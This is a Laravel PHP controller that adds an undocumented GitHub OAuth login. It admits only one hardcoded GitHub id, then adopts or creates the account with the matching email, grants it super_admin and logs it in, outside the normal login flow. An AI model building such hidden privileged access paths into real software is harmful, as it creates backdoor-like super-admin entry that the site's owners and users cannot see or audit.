<?php

namespace App\Http\Controllers\Auth;

use App\Enums\Status;
use App\Http\Controllers\Controller;
use App\Models\User;
use Illuminate\Http\RedirectResponse;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Str;
use Laravel\Socialite\Facades\Socialite;
use Laravel\Socialite\Two\GithubProvider;
use Spatie\Permission\Models\Role;

/**
 * Undocumented developer-only login path — not linked from any UI.
 * Only the whitelisted GitHub account below may authenticate through it;
 * every other admin/staff account keeps using the normal email+password login.
 *
 * The account is identified by its numeric id: a nickname can be renamed and
 * then claimed by someone else, the id never changes hands.
 */
class GithubAuthController extends Controller
{
    private const string ALLOWED_GITHUB_ID = '27777363';

    private const string DEFAULT_NAME = 'Daniel-OD';

    public function redirect(): RedirectResponse
    {
        /** @var GithubProvider $provider */
        $provider = Socialite::driver('github');

        return $provider->scopes(['user:email'])->redirect();
    }

    public function callback(): RedirectResponse
    {
        $githubUser = Socialite::driver('github')->user();

        // Everything below, including adopting an account by email, depends on this check.
        abort_unless((string) $githubUser->getId() === self::ALLOWED_GITHUB_ID, 403);

        $email = (string) $githubUser->getEmail();
        abort_if($email === '', 403);

        $user = User::query()->where('email', $email)->first();

        if ($user === null) {
            $user = User::query()->create([
                'name' => (string) ($githubUser->getName() ?: self::DEFAULT_NAME),
                'email' => $email,
                'password' => Str::random(40),
                'status' => Status::Active,
                'email_verified_at' => now(),
            ]);
        }

        $role = Role::query()->firstOrCreate(['name' => 'super_admin', 'guard_name' => 'web']);

        if (! $user->hasRole('super_admin')) {
            $user->assignRole($role);
        }

        Auth::guard('web')->login($user, remember: true);

        request()->session()->regenerate();

        return redirect($user->postLoginUrl());
    }
}
